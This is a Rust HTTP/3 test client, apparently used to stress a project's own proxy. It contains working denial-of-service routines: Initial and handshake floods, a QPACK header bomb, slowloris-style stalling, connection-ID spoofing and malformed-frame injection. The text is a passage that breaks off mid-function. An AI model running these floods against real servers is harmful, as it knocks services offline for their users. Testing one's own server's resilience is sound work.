//! QUIC/HTTP/3 クライアント（container_security P-03 / F-91 / F-93 攻撃モード）。
//!
//! 環境変数:
//! - VEIL_HOST / VEIL_SNI / VEIL_HTTP3_PORT (default 443)
//! - HTTP3_PATH (default /)
//! - HTTP3_MODE: get | handshake_flood | qpack_bomb | cid_spoof | malformed
//!               | handshake_slowloris | amplification_check | early_data_replay
//!               | grpc_malformed | grpc_header_spoof | grpc_slowloris | grpc_stream_reset
//!               | amplification_spoof | max_streams | migration_spoof | qpack_async_ref
//!               | stream_body_slowloris | qpack_memory_exhaustion
//!               | grpc_qpack_bomb | grpc_max_streams | grpc_half_closed | grpc_malicious_trailers
//!               | grpc_web_malformed | grpc_web_large_b64
//!               | flow_control_violation
//!               | grpc_oversized | grpc_infinite_streaming | grpc_fragmented_lpm
//!               | grpc_path_bypass | grpc_wasm_crash
//!               | control_stream_abuse | cid_exhaustion | token_spoofing
//!               | grpc_oversized_metadata | grpc_rst_flood
//!               | grpc_web_text_invalid_b64 | grpc_web_oversized_metadata
//!               | smuggling_cl_te | smuggling_dup_cl | smuggling_te_inject
//!               | websocket_bad_connect | websocket_missing_protocol
//!               | grpc_web_status_spoof | grpc_web_cors_origin
//!               | initial_flood（H3_FLOOD_CONNECTIONS、既定 5000）
//! - HTTP3_REPORT
//! - HTTP3_GRPC_PATH (default /grpc.test.v1.TestService/UnaryCall)
//! - AMPLIFICATION_STRICT (default 1): amplification_check で ratio>3 をエラーにする
//!
//! 終了: 0 = モード成功（攻撃系は crash せず完了）、1 = 失敗

use quiche::h3::NameValue;
use std::env;
use std::fs::OpenOptions;
use std::io::Write;
use std::net::{SocketAddr, ToSocketAddrs, UdpSocket};
use std::time::{Duration, Instant};

const DEFAULT_GRPC_PATH: &str = "/grpc.test.v1.TestService/UnaryCall";

fn log_line(path: &str, msg: &str) {
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(f, "{}", msg);
    }
    eprintln!("{}", msg);
}

fn main() {
    let host = env::var("VEIL_SNI")
        .or_else(|_| env::var("VEIL_HOST"))
        .unwrap_or_else(|_| "veil-proxy".into());
    let port: u16 = env::var("VEIL_HTTP3_PORT")
        .ok()
        .and_then(|s| s.parse().ok())
        .unwrap_or(443);
    let path = env::var("HTTP3_PATH").unwrap_or_else(|_| "/".into());
    let mode = env::var("HTTP3_MODE").unwrap_or_else(|_| "get".into());
    let report =
        env::var("HTTP3_REPORT").unwrap_or_else(|_| "/results/http3_client_report.txt".into());

    let _ = std::fs::write(&report, "");
    log_line(
        &report,
        &format!(
            "http3_client start host={} port={} path={} mode={}",
            host, port, path, mode
        ),
    );

    let grpc_path = env::var("HTTP3_GRPC_PATH").unwrap_or_else(|_| DEFAULT_GRPC_PATH.into());

    let result = match mode.as_str() {
        "get" | "" => send_http3_get(&host, port, &path).map(|n| format!("ok body_bytes={}", n)),
        "handshake_flood" => handshake_flood(&host, port, 200)
            .map(|n| format!("handshake_flood sent={} packets", n)),
        "qpack_bomb" => qpack_bomb(&host, port, &path)
            .map(|s| format!("qpack_bomb done status_or_err={}", s)),
        "cid_spoof" => cid_spoof(&host, port).map(|n| format!("cid_spoof sent={} packets", n)),
        "malformed" => malformed_frames(&host, port)
            .map(|s| format!("malformed done detail={}", s)),
        // F-92: Initial のみ送ってハンドシェイクを完了させず放置
        "handshake_slowloris" => handshake_slowloris(&host, port)
            .map(|s| format!("handshake_slowloris done detail={}", s)),
        // F-92/F-94: クライアント送信バイト vs サーバ応答バイトの増幅比（RFC 9000 ≤3x）
        "amplification_check" => amplification_check(&host, port)
            .map(|s| format!("amplification_check {}", s)),
        // F-94: 0-RTT / Early Data への非冪等 POST リプレイ
        "early_data_replay" => early_data_replay(&host, port, &path)
            .map(|s| format!("early_data_replay done detail={}", s)),
        // F-93: gRPC over HTTP/3 攻撃モード
        "grpc_malformed" => grpc_malformed(&host, port, &grpc_path)
            .map(|s| format!("grpc_malformed done detail={}", s)),
        "grpc_header_spoof" => grpc_header_spoof(&host, port, &grpc_path)
            .map(|s| format!("grpc_header_spoof done detail={}", s)),
        "grpc_slowloris" => grpc_slowloris(&host, port, &grpc_path)
            .map(|s| format!("grpc_slowloris done detail={}", s)),
        "grpc_stream_reset" => grpc_stream_reset(&host, port, &grpc_path)
            .map(|s| format!("grpc_stream_reset done detail={}", s)),
        // F-96: レポート §5.2 HTTP/3 セキュリティ
        "amplification_spoof" => amplification_spoof(&host, port)
            .map(|s| format!("amplification_spoof {}", s)),
        "max_streams" => max_streams_attack(&host, port, &path)
            .map(|s| format!("max_streams done detail={}", s)),
        "migration_spoof" => migration_spoof(&host, port)
            .map(|s| format!("migration_spoof done detail={}", s)),
        "qpack_async_ref" => qpack_async_ref(&host, port, &path)
            .map(|s| format!("qpack_async_ref done detail={}", s)),
        // F-97: レポート §4 フェーズ3
        "stream_body_slowloris" => stream_body_slowloris(&host, port, &path)
            .map(|s| format!("stream_body_slowloris done detail={}", s)),
        "qpack_memory_exhaustion" => qpack_memory_exhaustion(&host, port, &path)
            .map(|s| format!("qpack_memory_exhaustion done detail={}", s)),
        // F-97: :authority と Host 不一致 → 400 期待
        "authority_host_mismatch" => authority_host_mismatch(&host, port, &path)
            .map(|s| format!("authority_host_mismatch {}", s)),
        // F-99: gRPC over HTTP/3 攻撃モード拡張
        "grpc_qpack_bomb" => grpc_qpack_bomb(&host, port, &grpc_path)
            .map(|s| format!("grpc_qpack_bomb done detail={}", s)),
        "grpc_max_streams" => grpc_max_streams(&host, port, &grpc_path)
            .map(|s| format!("grpc_max_streams done detail={}", s)),
        "grpc_half_closed" => grpc_half_closed(&host, port, &grpc_path)
            .map(|s| format!("grpc_half_closed done detail={}", s)),
        "grpc_malicious_trailers" => grpc_malicious_trailers(&host, port, &grpc_path)
            .map(|s| format!("grpc_malicious_trailers done detail={}", s)),
        "grpc_web_malformed" => grpc_web_malformed(&host, port, &grpc_path)
            .map(|s| format!("grpc_web_malformed done detail={}", s)),
        "grpc_web_large_b64" => grpc_web_large_b64(&host, port, &grpc_path)
            .map(|s| format!("grpc_web_large_b64 done detail={}", s)),
        // F-101: QUIC フロー制御（MAX_DATA / MAX_STREAM_DATA）限界突破刺激
        "flow_control_violation" => flow_control_violation(&host, port, &path)
            .map(|s| format!("flow_control_violation done detail={}", s)),
        // F-103: gRPC over H3 攻撃 + QUIC コントロール層
        "grpc_oversized" => grpc_oversized(&host, port, &grpc_path)
            .map(|s| format!("grpc_oversized done detail={}", s)),
        "grpc_infinite_streaming" => grpc_infinite_streaming(&host, port, &grpc_path)
            .map(|s| format!("grpc_infinite_streaming done detail={}", s)),
        "grpc_fragmented_lpm" => grpc_fragmented_lpm(&host, port, &grpc_path)
            .map(|s| format!("grpc_fragmented_lpm done detail={}", s)),
        "grpc_path_bypass" => grpc_path_bypass(&host, port)
            .map(|s| format!("grpc_path_bypass done detail={}", s)),
        "grpc_wasm_crash" => grpc_wasm_crash(&host, port, &grpc_path)
            .map(|s| format!("grpc_wasm_crash done detail={}", s)),
        "control_stream_abuse" => control_stream_abuse(&host, port)
            .map(|s| format!("control_stream_abuse done detail={}", s)),
        "cid_exhaustion" => cid_exhaustion(&host, port)
            .map(|s| format!("cid_exhaustion done detail={}", s)),
        // F-279: 正しい ClientHello を持つ Initial を多数の送信元ポートから送り、ハンドシェイクを完了しない
        "initial_flood" => initial_flood(&host, port)
            .map(|s| format!("initial_flood done detail={}", s)),
        "token_spoofing" => token_spoofing(&host, port)
            .map(|s| format!("token_spoofing done detail={}", s)),
        // F-107: レポート Task 2 — 巨大メタデータ / RST フラッド / gRPC-Web 異常
        "grpc_oversized_metadata" => grpc_oversized_metadata(&host, port, &grpc_path)
            .map(|s| format!("grpc_oversized_metadata done detail={}", s)),
        "grpc_rst_flood" => grpc_rst_flood(&host, port, &grpc_path)
            .map(|s| format!("grpc_rst_flood done detail={}", s)),
        "grpc_web_text_invalid_b64" => grpc_web_text_invalid_b64(&host, port, &grpc_path)
            .map(|s| format!("grpc_web_text_invalid_b64 done detail={}", s)),
        "grpc_web_oversized_metadata" => grpc_web_oversized_metadata(&host, port, &grpc_path)
            .map(|s| format!("grpc_web_oversized_metadata done detail={}", s)),
        // F-109: H3 smuggling / WS / gRPC-Web CORS・status spoof
        "smuggling_cl_te" => smuggling_cl_te(&host, port, &path)
            .map(|s| format!("smuggling_cl_te done detail={}", s)),
        "smuggling_dup_cl" => smuggling_dup_cl(&host, port, &path)
            .map(|s| format!("smuggling_dup_cl done detail={}", s)),
        "smuggling_te_inject" => smuggling_te_inject(&host, port, &path)
            .map(|s| format!("smuggling_te_inject done detail={}", s)),
        "websocket_bad_connect" => websocket_bad_connect(&host, port, &path)
            .map(|s| format!("websocket_bad_connect done detail={}", s)),
        "websocket_missing_protocol" => websocket_missing_protocol(&host, port, &path)
            .map(|s| format!("websocket_missing_protocol done detail={}", s)),
        "grpc_web_status_spoof" => grpc_web_status_spoof(&host, port, &grpc_path)
            .map(|s| format!("grpc_web_status_spoof done detail={}", s)),
        "grpc_web_cors_origin" => grpc_web_cors_origin(&host, port, &grpc_path)
            .map(|s| format!("grpc_web_cors_origin done detail={}", s)),
        other => Err(format!("unknown HTTP3_MODE={}", other).into()),
    };

    match result {
        Ok(msg) => {
            log_line(&report, &format!("http3_client: {}", msg));
            std::process::exit(0);
        }
        Err(e) => {
            let msg = format!("{}", e);
            log_line(&report, &format!("http3_client: FAIL {}", msg));
            // 正常 GET / 不明モード / 厳格 amplification 超過は失敗扱い。
            // その他攻撃系はサーバ側 crash 検出を post-health に委ね 0 終了。
            if mode == "get"
                || mode.is_empty()
                || mode == "amplification_check"
                || mode == "amplification_spoof"
                || mode == "authority_host_mismatch"
                || msg.contains("AMPLIFICATION_EXCEEDED")
                || msg.starts_with("unknown HTTP3_MODE")
            {
                std::process::exit(1);
            }
            log_line(
                &report,
                &format!(
                    "http3_client: attack mode completed with client error (ok): {}",
                    msg
                ),
            );
            std::process::exit(0);
        }
    }
}

fn resolve(host: &str, port: u16) -> Result<SocketAddr, Box<dyn std::error::Error>> {
    format!("{}:{}", host, port)
        .to_socket_addrs()?
        .next()
        .ok_or_else(|| "DNS resolve failed".into())
}

fn handshake_flood(
    host: &str,
    port: u16,
    count: usize,
) -> Result<usize, Box<dyn std::error::Error>> {
    let peer = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_write_timeout(Some(Duration::from_secs(2)))?;
    socket.connect(peer)?;

    // QUIC long-header Initial 風の最小パケット（不正でも受信処理を刺激）
    let mut pkt = vec![0u8; 1200];
    pkt[0] = 0xc0; // long header, Initial
    // version draft/v1
    pkt[1..5].copy_from_slice(&1u32.to_be_bytes());
    pkt[5] = 8; // DCID len
    getrandom::getrandom(&mut pkt[6..14]).ok();
    pkt[14] = 0; // SCID len
    // 残りは乱数
    getrandom::getrandom(&mut pkt[15..]).ok();

    let mut sent = 0usize;
    for i in 0..count {
        // DCID を毎回変えてステートを増やす
        getrandom::getrandom(&mut pkt[6..14]).ok();
        pkt[15] = (i & 0xff) as u8;
        match socket.send(&pkt) {
            Ok(_) => sent += 1,
            Err(_) => break,
        }
    }
    Ok(sent)
}

fn cid_spoof(host: &str, port: u16) -> Result<usize, Box<dyn std::error::Error>> {
    let peer = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_write_timeout(Some(Duration::from_secs(2)))?;
    socket.connect(peer)?;

    let mut sent = 0usize;
    let mut pkt = [0u8; 64];
    for _ in 0..100 {
        pkt[0] = 0x40; // short header 風
        getrandom::getrandom(&mut pkt[1..]).ok();
        if socket.send(&pkt).is_ok() {
            sent += 1;
        }
    }
    Ok(sent)
}

fn malformed_frames(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    // 部分ハンドシェイク後にゴミ UDP を送り、生存確認はプローブ側
    let peer = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_read_timeout(Some(Duration::from_millis(200)))?;
    socket.set_write_timeout(Some(Duration::from_secs(2)))?;
    socket.connect(peer)?;

    let mut config = quiche::Config::new(quiche::PROTOCOL_VERSION)?;
    config.set_application_protos(quiche::h3::APPLICATION_PROTOCOL)?;
    config.verify_peer(false);
    config.set_max_idle_timeout(5_000);
    config.set_max_recv_udp_payload_size(1350);
    config.set_max_send_udp_payload_size(1350);
    config.set_initial_max_data(1_000_000);
    config.set_initial_max_stream_data_bidi_local(100_000);
    config.set_initial_max_stream_data_bidi_remote(100_000);
    config.set_initial_max_stream_data_uni(100_000);
    config.set_initial_max_streams_bidi(10);
    config.set_initial_max_streams_uni(10);
    config.set_disable_active_migration(true);

    let mut scid = [0u8; quiche::MAX_CONN_ID_LEN];
    getrandom::getrandom(&mut scid).ok();
    let scid = quiche::ConnectionId::from_ref(&scid);
    let mut conn = quiche::connect(Some(host), &scid, socket.local_addr()?, peer, &mut config)?;

    let mut buf = [0u8; 65535];
    let mut out = [0u8; 1350];
    let (write, _) = conn.send(&mut out)?;
    socket.send(&out[..write])?;

    // 数回ポンプ
    for _ in 0..10 {
        match socket.recv(&mut buf) {
            Ok(len) => {
                let recv_info = quiche::RecvInfo {
                    from: peer,
                    to: socket.local_addr()?,
                };
                let _ = conn.recv(&mut buf[..len], recv_info);
            }
            Err(_) => {}
        }
        while let Ok((write, _)) = conn.send(&mut out) {
            let _ = socket.send(&out[..write]);
        }
        if conn.is_established() {
            break;
        }
    }

    // 不正な H3 風バイト列を raw 送信
    let garbage = [0x01, 0xff, 0x00, 0x00, 0x10, 0xde, 0xad, 0xbe, 0xef];
    for _ in 0..20 {
        let _ = socket.send(&garbage);
        let mut junk = [0u8; 200];
        junk[0] = 0x40;
        getrandom::getrandom(&mut junk[1..]).ok();
        let _ = socket.send(&junk);
    }

    Ok(if conn.is_established() {
        "established_then_garbage".into()
    } else {
        "partial_hs_then_garbage".into()
    })
}

fn qpack_bomb(host: &str, port: u16, path: &str) -> Result<String, Box<dyn std::error::Error>> {
    let mut config = quiche::Config::new(quiche::PROTOCOL_VERSION)?;
    config.set_application_protos(quiche::h3::APPLICATION_PROTOCOL)?;
    config.verify_peer(false);
    config.set_max_idle_timeout(15_000);
    config.set_max_recv_udp_payload_size(1350);
    config.set_max_send_udp_payload_size(1350);
    config.set_initial_max_data(10_000_000);
    config.set_initial_max_stream_data_bidi_local(1_000_000);
    config.set_initial_max_stream_data_bidi_remote(1_000_000);
    config.set_initial_max_stream_data_uni(1_000_000);
    config.set_initial_max_streams_bidi(100);
    config.set_initial_max_streams_uni(100);
    config.set_disable_active_migration(true);

    let peer_addr = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_read_timeout(Some(Duration::from_millis(500)))?;
    socket.set_write_timeout(Some(Duration::from_secs(5)))?;
    socket.connect(peer_addr)?;

    let mut scid = [0u8; quiche::MAX_CONN_ID_LEN];
    getrandom::getrandom(&mut scid).map_err(|_| "random scid failed")?;
    let scid = quiche::ConnectionId::from_ref(&scid);
    let mut conn =
        quiche::connect(Some(host), &scid, socket.local_addr()?, peer_addr, &mut config)?;

    let mut buf = [0u8; 65535];
    let mut out = [0u8; 1350];
    let (write, _) = conn.send(&mut out)?;
    socket.send(&out[..write])?;

    let start = Instant::now();
    let timeout = Duration::from_secs(10);
    while !conn.is_established() {
        if start.elapsed() > timeout {
            return Err("QUIC handshake timeout".into());
        }
        match socket.recv(&mut buf) {
            Ok(len) => {
                let recv_info = quiche::RecvInfo {
                    from: peer_addr,
                    to: socket.local_addr()?,
                };
                conn.recv(&mut buf[..len], recv_info)?;
            }
            Err(e)
                if e.kind() == std::io::ErrorKind::WouldBlock
                    || e.kind() == std::io::ErrorKind::TimedOut => {}
            Err(e) => return Err(Box::new(e)),
        }
        // B-577: 期限の来た再送（PTO）を進める。最初の Initial が捨てられても、実際のクライアントと同じく送り直す
        // （期限が来ていなければ何もしない。受信の待ちは元のまま〈最長 500ms〉なので、再送はその刻みで出る）。
        // 確立した後の検査（`pump_io`）はタイマーを進めない（アイドルの期限等で検査の見るものを変えない）
        conn.on_timeout();
        while let Ok((write, _)) = conn.send(&mut out) {
            socket.send(&out[..write])?;
        }
    }

    let h3_config = quiche::h3::Config::new()?;
    let mut h3_conn = quiche::h3::Connection::with_transport(&mut conn, &h3_config)?;

    // 巨大ヘッダ多数（QPACK / ヘッダサイズ枯渇刺激）
    let big = "A".repeat(4096);
    let mut headers = vec![
        quiche::h3::Header::new(b":method", b"GET"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
    ];
    for i in 0..32 {
        let name = format!("x-bomb-{}", i);
        headers.push(quiche::h3::Header::new(name.as_bytes(), big.as_bytes()));
    }

    let send_result = h3_conn.send_request(&mut conn, &headers, true);
    while let Ok((write, _)) = conn.send(&mut out) {
        let _ = socket.send(&out[..write]);
    }

    match send_result {
        Ok(stream_id) => {
            let mut status: Option<u16> = None;
            let start = Instant::now();
            while start.elapsed() < Duration::from_secs(5) {
                match socket.recv(&mut buf) {
                    Ok(len) => {
                        let recv_info = quiche::RecvInfo {
                            from: peer_addr,
                            to: socket.local_addr()?,
                        };
                        let _ = conn.recv(&mut buf[..len], recv_info);
                    }
                    Err(_) => {}
                }
                loop {
                    match h3_conn.poll(&mut conn) {
                        Ok((id, quiche::h3::Event::Headers { list, .. })) if id == stream_id => {
                            for h in &list {
                                if h.name() == b":status" {
                                    status = std::str::from_utf8(h.value())
                                        .ok()
                                        .and_then(|s| s.parse().ok());
                                }
                            }
                        }
                        Ok((_, quiche::h3::Event::Finished)) => {
                            return Ok(format!("finished status={:?}", status));
                        }
                        Ok(_) => {}
                        Err(quiche::h3::Error::Done) => break,
                        Err(e) => return Ok(format!("h3_err={}", e)),
                    }
                }
                while let Ok((write, _)) = conn.send(&mut out) {
                    let _ = socket.send(&out[..write]);
                }
                if conn.is_closed() {
                    return Ok(format!("conn_closed status={:?}", status));
                }
            }
            Ok(format!("timeout status={:?}", status))
        }
        Err(e) => Ok(format!("send_rejected={}", e)),
    }
}

/// F-92: Initial 相当パケットを 1 回送り、ハンドシェイクを完了させずに待機する。
/// サーバがアイドルタイムアウトで状態を破棄してもクラッシュしないことをプローブ側 health で確認する。
/// F-279（B-222）: 偽装 Initial の洪水。`quiche::connect` で作った正しい Initial（ClientHello 入り）を、
/// 接続ごとに別の UDP ソケット（別の送信元ポート = 別のクライアントに見える）から 1 回だけ送り、
/// 以後は何もしない。サーバはハンドシェイクの状態を持つか Retry を返すかのどちらかになる。
/// 送信元 IP の偽装は権限が要るので、送信元ポートを変えて同じ効果（別の 4 タプル）を出す。
fn initial_flood(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let count: usize = env::var("H3_FLOOD_CONNECTIONS")
        .ok()
        .and_then(|s| s.parse().ok())
        .unwrap_or(5000);
    let peer = resolve(host, port)?;
    let mut config = make_config(30_000)?;
    let mut out = [0u8; 1350];
    let mut sent = 0usize;
    let mut retries = 0usize;
    let mut held = Vec::new();
    let mut buf = [0u8; 2048];
    for _ in 0..count {
        let socket = UdpSocket::bind("0.0.0.0:0")?;
        socket.set_nonblocking(true)?;
        socket.connect(peer)?;
        let mut scid = [0u8; quiche::MAX_CONN_ID_LEN];
        getrandom::getrandom(&mut scid).map_err(|_| "random scid failed")?;
        let scid = quiche::ConnectionId::from_ref(&scid);
        let mut conn = quiche::connect(Some(host), &scid, socket.local_addr()?, peer, &mut config)?;
        let (n, _) = conn.send(&mut out)?;
        if socket.send(&out[..n]).is_ok() {
            sent += 1;
        }
        // 応答（Retry・Initial）を数えるだけで返事はしない。ソケットは最後まで持つ（ポートを使い回さない）
        while let Ok(m) = socket.recv(&mut buf) {
            if m > 0 && buf[0] & 0xf0 == 0xf0 {
                retries += 1;
            }
        }
        held.push(socket);
        // ファイル記述子を使い切らないよう、古いものから閉じる
        if held.len() > 900 {
            held.remove(0);
        }
    }
    Ok(format!("sent={} retry_responses_seen={}", sent, retries))
}

fn handshake_slowloris(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let peer = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_read_timeout(Some(Duration::from_millis(300)))?;
    socket.set_write_timeout(Some(Duration::from_secs(2)))?;
    socket.connect(peer)?;

    let mut pkt = vec![0u8; 1200];
    pkt[0] = 0xc0; // long header, Initial
    pkt[1..5].copy_from_slice(&1u32.to_be_bytes());
    pkt[5] = 8;
    getrandom::getrandom(&mut pkt[6..14]).ok();
    pkt[14] = 0;
    getrandom::getrandom(&mut pkt[15..]).ok();
    socket.send(&pkt)?;

    // 応答を軽く読み捨てつつ ~5 秒放置（ハンドシェイク未完了）
    let mut buf = [0u8; 2048];
    let mut recv_bytes = 0usize;
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(5) {
        match socket.recv(&mut buf) {
            Ok(n) => recv_bytes += n,
            Err(_) => std::thread::sleep(Duration::from_millis(100)),
        }
    }
    Ok(format!("idle_5s recv_bytes={}", recv_bytes))
}

/// F-92: 不完全ハンドシェイク時の UDP 増幅比を概算する。
/// クライアント送信合計とサーバ応答合計を比較し、極端な増幅がないことをログする。
/// （真の IP spoof は権限・ネットワーク制約で不可。増幅耐性の観測用。）
fn amplification_check(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let peer = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_read_timeout(Some(Duration::from_millis(200)))?;
    socket.set_write_timeout(Some(Duration::from_secs(2)))?;
    socket.connect(peer)?;

    // 小さな Initial 風パケットを数回送る
    let mut sent = 0usize;
    let mut recv = 0usize;
    let mut pkt = vec![0u8; 200]; // 意図的に小さめ（増幅誘発用）
    pkt[0] = 0xc0;
    pkt[1..5].copy_from_slice(&1u32.to_be_bytes());
    pkt[5] = 8;
    getrandom::getrandom(&mut pkt[6..14]).ok();
    pkt[14] = 0;

    for i in 0..10 {
        getrandom::getrandom(&mut pkt[6..14]).ok();
        pkt[15] = (i & 0xff) as u8;
        match socket.send(&pkt) {
            Ok(n) => sent += n,
            Err(_) => break,
        }
        let mut buf = [0u8; 65535];
        let deadline = Instant::now() + Duration::from_millis(150);
        while Instant::now() < deadline {
            match socket.recv(&mut buf) {
                Ok(n) => recv += n,
                Err(_) => break,
            }
        }
    }

    let ratio = if sent == 0 {
        0.0
    } else {
        recv as f64 / sent as f64
    };
    // RFC 9000 §8: アドレス検証前は送信量の 3 倍を超えてはならない。
    // AMPLIFICATION_STRICT=1（既定）で ratio>3 をエラーにする（F-94）。
    let strict = env::var("AMPLIFICATION_STRICT")
        .map(|v| v != "0" && !v.eq_ignore_ascii_case("false"))
        .unwrap_or(true);
    let detail = format!(
        "sent={} recv={} ratio={:.2} (RFC9000 anti-amplification limit=3 before path validation)",
        sent, recv, ratio
    );
    if strict && sent > 0 && ratio > 3.0 {
        return Err(format!("AMPLIFICATION_EXCEEDED {}", detail).into());
    }
    Ok(detail)
}

/// F-94: 0-RTT リプレイ近似 — セッション確立後に非冪等 POST を複数回送り、
/// サーバがクラッシュせず安全に拒否または 1 回処理に留まること（health はプローブ側）。
/// 真の 0-RTT チケット再利用は quiche セッション永続化が必要なため、
/// ここでは「短時間に同一非冪等 POST を連打」してリプレイ面を近似する。
fn early_data_replay(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    // 1 回目: セッション確立 + GET
    let _ = send_http3_get(host, port, path);

    let mut ok = 0u32;
    let mut err = 0u32;
    let body = b"non-idempotent-replay-body";
    for i in 0..5 {
        match send_http3_post(host, port, path, body) {
            Ok(_) => ok += 1,
            Err(e) => {
                err += 1;
                // 接続拒否・リセットは安全な失敗として許容
                let _ = e;
            }
        }
        // わずかに間隔を空けてリプレイ列を作る
        std::thread::sleep(Duration::from_millis(20 + i as u64 * 5));
    }
    Ok(format!(
        "replay_posts ok={} err={} (crash check deferred to post-health)",
        ok, err
    ))
}

fn send_http3_post(
    host: &str,
    port: u16,
    path: &str,
    body: &[u8],
) -> Result<usize, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 10_000)?;
    let cl = body.len().to_string();
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/octet-stream"),
        quiche::h3::Header::new(b"content-length", cl.as_bytes()),
    ];
    let stream_id = session
        .h3
        .send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, body, true)?;
    pump_io(&mut session);

    let mut total = 0usize;
    let start = Instant::now();
    let timeout = Duration::from_secs(5);
    while start.elapsed() < timeout {
        match session.socket.recv(&mut session.buf) {
            Ok(len) => {
                let recv_info = quiche::RecvInfo {
                    from: session.peer_addr,
                    to: session.socket.local_addr()?,
                };
                session.conn.recv(&mut session.buf[..len], recv_info)?;
            }
            Err(e)
                if e.kind() == std::io::ErrorKind::WouldBlock
                    || e.kind() == std::io::ErrorKind::TimedOut =>
            {
                if session.conn.is_closed() {
                    break;
                }
            }
            Err(e) => return Err(Box::new(e)),
        }
        loop {
            match session.h3.poll(&mut session.conn) {
                Ok((id, quiche::h3::Event::Data)) if id == stream_id => {
                    while let Ok(n) =
                        session
                            .h3
                            .recv_body(&mut session.conn, id, &mut session.buf)
                    {
                        total += n;
                        if n == 0 {
                            break;
                        }
                    }
                }
                Ok((id, quiche::h3::Event::Finished)) if id == stream_id => {
                    return Ok(total);
                }
                Ok((id, quiche::h3::Event::Reset(_))) if id == stream_id => {
                    return Ok(total);
                }
                Ok(_) => {}
                Err(quiche::h3::Error::Done) => break,
                Err(e) => return Err(Box::new(e)),
            }
        }
        pump_io(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }
    Ok(total)
}

/// quiche 接続 + H3 トランスポートの共通セットアップ。
struct H3Session {
    socket: UdpSocket,
    peer_addr: SocketAddr,
    conn: quiche::Connection,
    h3: quiche::h3::Connection,
    buf: [u8; 65535],
    out: [u8; 1350],
}

fn make_config(idle_ms: u64) -> Result<quiche::Config, Box<dyn std::error::Error>> {
    let mut config = quiche::Config::new(quiche::PROTOCOL_VERSION)?;
    config.set_application_protos(quiche::h3::APPLICATION_PROTOCOL)?;
    config.verify_peer(false);
    config.set_max_idle_timeout(idle_ms);
    config.set_max_recv_udp_payload_size(1350);
    config.set_max_send_udp_payload_size(1350);
    config.set_initial_max_data(10_000_000);
    config.set_initial_max_stream_data_bidi_local(1_000_000);
    config.set_initial_max_stream_data_bidi_remote(1_000_000);
    config.set_initial_max_stream_data_uni(1_000_000);
    config.set_initial_max_streams_bidi(100);
    config.set_initial_max_streams_uni(100);
    config.set_disable_active_migration(true);
    Ok(config)
}

fn establish_h3(host: &str, port: u16, idle_ms: u64) -> Result<H3Session, Box<dyn std::error::Error>> {
    let mut config = make_config(idle_ms)?;
    let peer_addr = resolve(host, port)?;
    let socket = UdpSocket::bind("0.0.0.0:0")?;
    socket.set_read_timeout(Some(Duration::from_millis(500)))?;
    socket.set_write_timeout(Some(Duration::from_secs(5)))?;
    socket.connect(peer_addr)?;

    let mut scid = [0u8; quiche::MAX_CONN_ID_LEN];
    getrandom::getrandom(&mut scid).map_err(|_| "random scid failed")?;
    let scid = quiche::ConnectionId::from_ref(&scid);
    let mut conn =
        quiche::connect(Some(host), &scid, socket.local_addr()?, peer_addr, &mut config)?;

    let mut buf = [0u8; 65535];
    let mut out = [0u8; 1350];
    let (write, _) = conn.send(&mut out)?;
    socket.send(&out[..write])?;

    let start = Instant::now();
    let timeout = Duration::from_secs(15);
    while !conn.is_established() {
        if start.elapsed() > timeout {
            return Err("QUIC handshake timeout".into());
        }
        match socket.recv(&mut buf) {
            Ok(len) => {
                let recv_info = quiche::RecvInfo {
                    from: peer_addr,
                    to: socket.local_addr()?,
                };
                conn.recv(&mut buf[..len], recv_info)?;
            }
            Err(e)
                if e.kind() == std::io::ErrorKind::WouldBlock
                    || e.kind() == std::io::ErrorKind::TimedOut => {}
            Err(e) => return Err(Box::new(e)),
        }
        // B-577: 期限の来た再送（PTO）を進める。最初の Initial が捨てられても、実際のクライアントと同じく送り直す
        // （期限が来ていなければ何もしない。受信の待ちは元のまま〈最長 500ms〉なので、再送はその刻みで出る）。
        // 確立した後の検査（`pump_io`）はタイマーを進めない（アイドルの期限等で検査の見るものを変えない）
        conn.on_timeout();
        while let Ok((write, _)) = conn.send(&mut out) {
            socket.send(&out[..write])?;
        }
    }

    // settle
    let settle_start = Instant::now();
    while settle_start.elapsed() < Duration::from_millis(300) {
        while let Ok((write, _)) = conn.send(&mut out) {
            socket.send(&out[..write])?;
        }
        match socket.recv(&mut buf) {
            Ok(len) => {
                let recv_info = quiche::RecvInfo {
                    from: peer_addr,
                    to: socket.local_addr()?,
                };
                let _ = conn.recv(&mut buf[..len], recv_info);
            }
            Err(_) => {}
        }
    }

    let h3_config = quiche::h3::Config::new()?;
    let h3 = quiche::h3::Connection::with_transport(&mut conn, &h3_config)?;
    Ok(H3Session {
        socket,
        peer_addr,
        conn,
        h3,
        buf,
        out,
    })
}

fn pump_io(session: &mut H3Session) {
    while let Ok((write, _)) = session.conn.send(&mut session.out) {
        let _ = session.socket.send(&session.out[..write]);
    }
    match session.socket.recv(&mut session.buf) {
        Ok(len) => {
            let recv_info = quiche::RecvInfo {
                from: session.peer_addr,
                to: session.socket.local_addr().unwrap_or(session.peer_addr),
            };
            let _ = session.conn.recv(&mut session.buf[..len], recv_info);
        }
